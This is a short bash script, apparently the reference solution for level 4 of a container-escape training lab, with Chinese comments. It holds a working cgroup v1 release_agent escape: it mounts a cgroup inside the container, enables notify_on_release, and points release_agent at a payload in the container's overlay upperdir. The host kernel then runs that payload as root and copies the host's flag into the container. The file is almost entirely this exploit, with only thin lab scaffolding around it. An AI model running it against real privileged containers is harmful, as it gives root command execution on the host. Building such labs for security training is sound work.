#!/usr/bin/env bash
# 第 4 关参考解法：用 cgroup v1 的 release_agent，让内核以宿主身份执行命令，
# 把宿主机上的 flag 复制到容器 rootfs（宿主侧路径），再在容器里读出来。
here="$(cd "$(dirname "$0")" && pwd)"
# shellcheck source-path=SCRIPTDIR
# shellcheck source=../../scripts/lib.sh
. "$here/../../scripts/lib.sh"
lab::init_docker
FP="$(lab::flag_path 04)"
script=$(cat <<EOS
set -e
mkdir -p /tmp/cg
mount -t cgroup -o none,name=esc\$\$ cgroup /tmp/cg 2>/dev/null || mount -t cgroup -o rdma cgroup /tmp/cg 2>/dev/null
mkdir -p /tmp/cg/x
echo 1 > /tmp/cg/x/notify_on_release
hp=\$(sed -n 's/.*upperdir=\([^,]*\).*/\1/p' /proc/self/mountinfo | head -1)
echo "\$hp/cmd" > /tmp/cg/release_agent
printf '#!/bin/sh\ncat $FP > %s/flagout 2>/dev/null\n' "\$hp" > /cmd
chmod +x /cmd
sh -c 'echo \$\$ > /tmp/cg/x/cgroup.procs'
sleep 1
cat /flagout 2>/dev/null
EOS
)
captured="$(printf '%s\n' "$script" | $DOCKER exec -i escape-lab-04 sh -s)"
echo "抓到：$captured"
lab::check_flag 04 "$captured"
